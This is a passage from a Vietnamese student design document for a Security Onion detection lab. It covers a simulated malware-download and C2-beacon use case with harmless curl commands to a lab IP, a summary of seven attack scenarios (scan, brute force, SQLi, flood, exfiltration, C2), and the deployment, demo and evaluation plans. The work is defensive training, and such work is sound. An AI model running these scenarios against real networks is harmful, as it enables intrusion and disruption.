> **Định nghĩa chặt (chống lạm dụng khái niệm):** **Không** gọi mọi kết nối lạ là "C2". Để gọi là C2, phải tái tạo **đặc điểm giao tiếp C2 quan sát được** (ví dụ beacon đều đặn tới một đích) và nêu rõ **giới hạn phát hiện**. Trong lab, đây là **mô phỏng đặc điểm**, không phải malware thực chiến.

> **Phạm vi đạo đức & kỹ thuật:** Đồ án **không** xây dựng mã độc/reverse shell thực tế. Phần "phát tán" chỉ dùng một **file test vô hại** (ví dụ file đánh dấu EICAR hoặc một file nhị phân test được định danh rõ) để sinh sự kiện "tải file" cho Zeek/Strelka; phần "C2" chỉ tái tạo **mẫu beacon** bằng kết nối định kỳ vô hại. Trọng tâm là **phát hiện**, không phải tạo công cụ tấn công.

#### C. Kịch bản thực nghiệm

**Bước 0 — Chuẩn bị file mẫu trên ATK (ghi rõ đặc tả để đối chiếu):**

| Thuộc tính | Giá trị dùng trong lab |
|---|---|
| Tên file | `testfile.bin` |
| Loại | file nhị phân vô hại (hoặc file đánh dấu EICAR nếu muốn test AV-signature) |
| Kích thước | ~64 KB (dưới ngưỡng stream depth để tránh bị cắt) |
| Nội dung | chuỗi test cố định, không chứa dữ liệu thật |

```bash
# ATK: tạo file mẫu kích thước xác định + HASH SHA-256 BAN ĐẦU để đối chiếu
head -c 65536 /dev/urandom > testfile.bin
sha256sum testfile.bin   # <-- lưu lại giá trị này làm hash gốc để so với files.log
```

**Quy trình:**
1. VIC tải file test từ ATK qua HTTP (file đi qua link được sniff → Zeek ghi `files.log`).
2. VIC tạo **mẫu beacon**: kết nối định kỳ (ví dụ mỗi 30s) tới ATK để mô phỏng đặc điểm C2.

```bash
# ATK: phục vụ file test vô hại (bind vào NIC lab, GET là đủ)
python3 -m http.server 8000 --bind 10.10.10.10

# VIC: tải file test (file đi qua link được sniff → Zeek ghi files.log)
curl -O http://10.10.10.10:8000/testfile.bin

# VIC: mô phỏng beacon C2 vô hại — kết nối định kỳ, KHÔNG thực thi lệnh từ xa
while true; do curl -s http://10.10.10.10:8000/beacon >/dev/null; sleep 30; done
```

**Xác định rõ các thành phần (để kiểm chứng, không mặc định):**
- **Nguồn log ghi file metadata:** Zeek `files.log` (fuid, mime_type, seen_bytes, hash nếu bật).
- **Cơ chế trích xuất file bytes:** Zeek file-extraction / **Strelka** — **phải xác minh đã bật**; `[NEED CONFIRMATION]` cấu hình mặc định của SO 3.3.0 có bật extraction/hashing cho HTTP file hay không.
- **Thành phần phân tích file/hash:** Strelka (scan/YARA) và tra hash (VirusTotal chỉ-hash nếu khả dụng).

- **Dừng/khôi phục:** kill vòng lặp; snapshot VIC.

#### D. Cơ chế phát hiện
- **Phân biệt file metadata vs file được trích xuất (quan trọng, tiếp thu):**
  - **File metadata (`files.log`):** Zeek ghi *bản ghi* về mỗi file thấy qua mạng — `fuid`, `mime_type`, `source`, `seen_bytes`, và **hash nếu bật hashing analyzer**. Đây là **metadata**, không phải bản thân file. Mặc định bật hash hay không **tùy cấu hình** → `CẦN XÁC MINH` (nếu chưa bật `SHA256`/`MD5` cho files thì sẽ không có hash trong `files.log`).
  - **File được trích xuất (extracted file):** để có **bytes thật** của file, cần cơ chế **file extraction** (Zeek file-extraction hoặc **Strelka** scan). File trích xuất nằm ở thư mục riêng, khác với dòng metadata trong `files.log`.
  - Hệ quả: *tra cứu reputation bằng hash* chỉ làm được khi **hashing đã bật**; *quét YARA/scan nội dung* cần **file đã trích xuất** (Strelka).
- **Tra cứu reputation:** nếu có hash, tra VirusTotal **chỉ bằng hash** (không upload file/dữ liệu nhạy cảm). `CẦN XÁC MINH` khả năng/điều kiện tích hợp VT theo phiên bản SO.
- **Zeek conn.log:** phát hiện **beaconing** — các kết nối cách đều tới cùng đích, duration/bytes tương tự.
- **Zeek http.log/ssl.log:** host/URI/SNI bất thường, user-agent lạ.
- **Suricata:** rule C2/known-bad (nếu dùng IOC), rule tải EXE/banner server. `CẦN XÁC MINH`
- **Elastic Agent (host):** sự kiện tạo tiến trình/kết nối outbound trên VIC — đối chiếu network↔endpoint.
- **Rule tùy chỉnh:** phát hiện chu kỳ kết nối đều (jitter thấp) tới một đích.
- **Giới hạn:** C2 thật thường mã hóa, domain-fronting, jitter cao → khó; mô phỏng lab đơn giản hơn thực tế. **Thêm:** file tải về nếu > ~1 MB có thể bị cắt trong Suricata PCAP (stream depth). Hash trong `files.log` (nếu **đã bật hashing**) được tính qua phân tích file của Zeek, độc lập với PCAP; nhưng nếu hashing/extraction **chưa bật** thì sẽ **không** có hash/bytes để tra cứu — phải cấu hình trước.

#### E. Bằng chứng
files.log (metadata; hash **nếu bật**) · hash SHA-256 gốc (Bước 0) để đối chiếu · conn.log (mẫu beacon đều đặn) · http/ssl.log · PCAP · host log (Elastic Agent) · source/dest IP · chu kỳ beacon (timestamp) · ảnh SOC · (nếu có) kết quả Strelka/tra hash.

#### F. Kết quả mong đợi (phân biệt rõ các mức, không mặc định file luôn được trích xuất)
- **Pass (metadata):** `files.log` ghi nhận file đi qua (fuid, mime_type, seen_bytes) **và** conn.log cho thấy mẫu beacon đều.
- **Pass (hash đối chiếu):** chỉ khi **hashing đã bật** — hash trong `files.log` khớp hash SHA-256 gốc đã tính ở Bước 0.
- **Pass (extraction/scan):** chỉ khi **file extraction đã bật** — Strelka trích được bytes và scan.
- **Fail có điều kiện:** nếu **không có hash** → kết luận "hashing chưa bật", **không** coi là lỗi phát hiện; ghi rõ để bật hashing rồi chạy lại. Nếu **không trích xuất được file** → ghi "extraction chưa bật/không hỗ trợ cho flow này", vẫn giữ bằng chứng metadata.
- **Fail (thật):** không có `files.log` dù file đã truyền qua link sniff → kiểm tra Zeek/visibility.
- **FP/FN:** FP khi app hợp lệ poll định kỳ (update check); FN khi C2 jitter cao/mã hóa tốt.

#### G. Bảng Test Case

| Test ID | Điều kiện | Hành động | Kết quả mong đợi | Bằng chứng | Pass/Fail |
|---|---|---|---|---|---|
| UC07-T1 | Visibility OK, Agent trên VIC | Tải file test + beacon 30s | files.log (metadata; hash nếu bật) + conn.log beacon | files.log, conn.log, host log, PCAP | `CẦN KIỂM THỬ` |
| UC07-T1b (hash — có điều kiện) | **Đã bật hashing** | Tải file test | hash files.log khớp hash gốc Bước 0 | files.log hash | `CẦN XÁC MINH` bật hashing |
| UC07-T2 (đối chứng) | Duyệt web ngẫu nhiên | GET vài trang khác nhau | Không mẫu beacon đều | conn.log rải rác | `CẦN KIỂM THỬ` |

#### H. Câu hỏi phản biện
1. *Làm sao chứng minh đây là C2 chứ không phải HTTP bình thường?* → Mẫu **beaconing đều đặn** tới cùng đích + tương quan host log, không chỉ một kết nối lạ; nêu rõ đây là *đặc điểm*, không phải bằng chứng tuyệt đối.
2. *Nếu C2 mã hóa (HTTPS) thì phát hiện kiểu gì?* → Dựa metadata (nhịp beacon, kích thước, SNI, JA3 nếu có) + host log; giảm độ chắc chắn.
3. *Vì sao cần Elastic Agent ở use case này mà UC khác không bắt buộc?* → Để đối chiếu hành vi thực thi trên host với kết nối mạng — C2 là ca điển hình cần cả hai góc nhìn.
4. *VirusTotal dùng thế nào cho an toàn?* → Chỉ tra **hash**, không upload file/dữ liệu nội bộ; nêu hạn chế về quyền riêng tư.

---

## 11. Bảng tổng hợp 7 use case

| UC | Hành vi | Attacker | Victim/Target | Dấu hiệu phát hiện chính | Thành phần chính | Bằng chứng cốt lõi |
|---|---|---|---|---|---|---|
| UC01 | Port scan/recon | ATK 10.10.10.10 | MS2 10.10.10.30 | Nhiều cổng/đích distinct, S0/REJ | **Zeek conn.log** (chính) + Suricata nếu rule xác minh | conn.log, PCAP (alert nếu có) |
| UC02 | Brute-force FTP | ATK | MS2:21 | Chuỗi 530 lặp, nhiều phiên:21 | **Zeek ftp.log** (chính) + Suricata nếu rule xác minh | ftp.log, conn.log, PCAP (alert nếu có) |
| UC03 | FTP file access/transfer monitoring | ATK | MS2:21 | RETR/STOR + tên file | Zeek ftp/files.log | ftp.log, files.log |
| UC04 | SQL Injection | ATK | DVWA trên VIC 10.10.10.20:80 | Payload SQL trong URI + lỗi DBMS | Zeek http.log (chính) + Suricata nếu rule | http.log, PCAP (alert nếu có) |
| UC05 | DoS/flood 1 nguồn | ATK | MS2:21 | SYN flood, S0 tăng vọt | Custom rule + Zeek conn.log | custom alert, conn.log, dashboard |
| UC06 | HTTP exfiltration | VIC 10.10.10.20 | ATK (điểm nhận) | POST lớn + Base64 tới đích lạ | Zeek http.log + CyberChef | http.log, PCAP, giải mã |
| UC07 | Malware/C2 (mô phỏng) | ATK (C2 server) | VIC | Download file (hash) + beacon đều | Zeek files/conn.log + Agent | files.log, conn.log, host log |

> Bảng này cho giảng viên thấy phạm vi kiểm thử phủ: recon → credential access → web exploit → impact(DoS) → exfiltration → C2, trải nhiều giai đoạn của chuỗi tấn công.

---

## 12. Quy trình triển khai

```mermaid
flowchart TD
    A["1. Chuẩn bị host + VMware<br/>tạo VMnet1/VMnet10/VMnet8"] --> B["2. Cài Security Onion (VM1)<br/>Standalone mode · 24GB+/200GB"]
    B --> C["3. Cấu hình NIC: quản trị 10.10.1.2 + sniff (no IP, promiscuous)"]
    C --> D["4. Cài ATK/VIC/MS2, đặt IP VMnet10"]
    D --> E["5. Cài Elastic Agent trên VIC/ATK (Fleet)"]
    E --> F["6. GỠ NIC NAT (VMnet8)"]
    F --> G["7. TEST VISIBILITY (tcpdump trên NIC sniff)"]
    G -->|OK| H["8. Nạp ruleset + tạo custom rules"]
    G -->|Fail| G2["7b. Chuyển phương án mirror (mục 7.4)<br/>cập nhật sơ đồ"] --> G
    H --> I["9. Snapshot baseline tất cả VM"]
    I --> J["10. Chạy lần lượt UC01..UC07, thu bằng chứng"]
    J --> K["11. Khôi phục snapshot sau mỗi UC"]
    K --> L["12. Tổng hợp đánh giá"]
```

**Checklist triển khai:**
- [ ] VMnet10 thật sự không gateway.
- [ ] NIC sniff promiscuous, không IP.
- [ ] Visibility test PASS (bằng chứng lưu lại). `CẦN KIỂM THỬ`
- [ ] Ruleset cập nhật; custom rule UC05/UC04/UC06 nạp đúng.
- [ ] SOC Console truy cập được từ host qua HTTPS.
- [ ] Snapshot baseline từng VM.

---

## 13. Kịch bản demo

Thời lượng gợi ý ~15–20 phút, chọn **3 use case mạnh** để demo trực tiếp (UC02 brute-force, UC04 SQLi, UC05 DoS), nhắc các UC còn lại qua bằng chứng đã thu.

| Bước | Thao tác | Màn hình chiếu |
|---|---|---|
| 1 | Giới thiệu kiến trúc + trust boundary | Sơ đồ mục 5.1 |
| 2 | Chứng minh visibility (tcpdump sniff) | Terminal SO |
| 3 | UC02: chạy brute-force → chỉ chuỗi 530 | SOC Alerts + ftp.log |
| 4 | Pivot Alert→Hunt→PCAP | SOC Hunt/PCAP |
| 5 | UC04: gửi SQLi → http.log payload | SOC + http.log |
| 6 | UC05: flood ngắn → custom alert bắn | SOC Dashboards |
| 7 | Mở một Case, gán bằng chứng | SOC Cases |
| 8 | Nêu giới hạn (DoS≠DDoS, HTTPS mù nội dung) | Slide kết |

---

## 14. Phương pháp kiểm thử và đánh giá

### 14.1. Tiêu chí đánh giá hệ thống

| Tiêu chí | Cách đo | Ghi chú |
|---|---|---|
| Khả năng quan sát traffic | Visibility test pass/fail cho unicast | Điều kiện tiên quyết |
| Khả năng tạo log | Có đủ conn/http/dns/ftp/files.log cho từng UC | Kiểm tra theo UC |
| Khả năng phát hiện | Mỗi UC có alert/log đúng kỳ vọng | Pass/Fail theo Test Case |
| Khả năng điều tra | Pivot Alert→Hunt→PCAP→Case hoạt động | Định tính |
| Tính ổn định | SO chạy liên tục qua các UC, không treo | `CẦN KIỂM THỬ` |
| Tài nguyên | CPU/RAM/disk của VM1 khi tải | Đo thực tế |

### 14.2. Phân biệt bốn mức kết quả (bắt buộc)

```
Detection success   : SO sinh tín hiệu (alert/log) đúng với hành vi
Alert generation    : có alert cụ thể (có thể FP)
Analyst investigation: analyst pivot và dựng lại được câu chuyện
Incident confirmation: xác nhận có sự cố thật, mở Case
```

Một UC có thể "Detection success" ở mức log nhưng **không** có "Alert generation" (ví dụ UC03 chủ yếu Zeek) — phải ghi đúng, không đánh đồng.

### 14.3. Nguyên tắc số liệu

- **Không** điền "tỷ lệ phát hiện 95%" hay số liệu giả. Mọi con số chỉ xuất hiện sau thực nghiệm, kèm cách đo.
- Kết quả định tính (pass/fail theo Test Case) là chính; định lượng (độ trễ, tài nguyên) đo thực tế khi có lab.

---

## 15. Rủi ro, giới hạn và hướng phát triển

### 15.1. Rủi ro & giảm thiểu

| Rủi ro | Ảnh hưởng | Giảm thiểu |
|---|---|---|
| Mirror unicast không đạt | Mù traffic ATK↔VIC | Visibility test + phương án 7.4 |
| RAM VM1 ở sàn 24 GB (Standalone) | SO không ổn định khi tải | Bật swap; nâng 32 GB nếu host cho phép; đo thực tế |
| Flood làm treo MS2 | Mất VM | Flood ngắn, snapshot trước |
| Lab rò ra ngoài | An toàn | Gỡ NAT, VMnet10 no gateway |
| FP nhiễu khi demo | Khó thuyết phục | Có test đối chứng cho mỗi UC |

### 15.2. Giới hạn cốt lõi (nêu thẳng)

- NSM thuần **mù nội dung mã hóa** (HTTPS/FTPS/C2 mã hóa) → nhiều UC giảm hiệu lực.
- DoS lab là **một nguồn**, không đại diện DDoS.
- Threshold-based rule dễ FP/FN; chưa có phân tích hành vi nâng cao.
- Phụ thuộc visibility của VMware Workstation — không phải môi trường production.

### 15.3. Hướng phát triển → cầu nối sang Đồ án 2

- Giảm **alert fatigue** và hỗ trợ **triage** bằng AI/LLM.
- Bổ sung ngữ cảnh tri thức bằng **RAG**.
- Tự động hóa phản ứng có kiểm soát (**SOAR**) với **human-in-the-loop**.

> Đồ án 2 kế thừa toàn bộ hạ tầng, IP, VM, 7 use case ở đây và **chỉ** thêm các lớp phân tích/phản ứng.

---

## 16. Tài liệu tham khảo

> Ưu tiên tài liệu chính thức; đối chiếu đúng phiên bản Security Onion 3.3.x khi triển khai. Các mục `CẦN XÁC MINH` phải tra cứu trực tiếp.

1. Security Onion — Official Documentation (docs.securityonion.net/en/3/): **đã đối chiếu** — (a) min specs Standalone 4 CPU/24 GB/200 GB/2 NIC; (b) Eval/Import **không chạy Logstash** nên không nhận Elastic Agent → chọn Standalone; (c) full packet capture ở Eval/Standalone do **Suricata** ghi `/nsm/suripcap/`; stream depth **1 MB**/flow là giá trị nêu trong docs nhánh 2.4 — `[NEED CONFIRMATION]` cho build 3.3.0; (d) Elastic Agent cần Logstash. Các trang: `/en/3/main/hardware/`, `/en/3/main/full-packet-capture/`, `/en/3/main/elastic-agent/`, `/en/2.4/suricata.html#pcap`, `/en/2.4/stenographer.html`.
2. Suricata — Official Documentation (docs.suricata.io): EVE JSON, rule syntax, thresholds/detection_filter.
3. Zeek — Official Documentation (docs.zeek.org): conn.log, http.log, dns.log, ssl.log, ftp.log, files.log, weird/notice.
4. Emerging Threats — ET OPEN Ruleset: các sid dùng cho scan/brute-force/SQLi/C2 `CẦN XÁC MINH` sid cụ thể.
5. VMware Workstation — Networking & Virtual Network Editor: host-only networks, promiscuous mode, giới hạn mirroring `CẦN XÁC MINH`.
6. MITRE ATT&CK (attack.mitre.org): T1046 (recon), T1110 (brute-force), T1498/T1499 (DoS), **T1048/T1048.003** (exfil over alternative/unencrypted non-C2 protocol — UC06, **thay cho T1041**), T1071/T1105 (C2/transfer — UC07). `CẦN XÁC MINH` ánh xạ.
7. Báo cáo nhóm trước — "Triển khai hệ thống giám sát và vận hành an ninh mạng sử dụng Security Onion" (Nhóm 17): tham khảo painpoint, danh mục thành phần SOC, 5 kịch bản gốc (được mở rộng/điều chỉnh thành 7 use case trong tài liệu này).

---

> **Phân biệt nguồn:** Kiến trúc hai-mạng (VMnet1 quản trị / VMnet10 cô lập), thiết kế NIC sniff không IP, yêu cầu kiểm chứng visibility, cách gọi đúng DoS/flood vs DDoS, và bộ 7 use case có Test Case + câu hỏi phản biện là **thiết kế mới** trong đồ án này. Danh mục thành phần Security Onion và ý tưởng 5 kịch bản demo kế thừa và mở rộng từ báo cáo Nhóm 17.
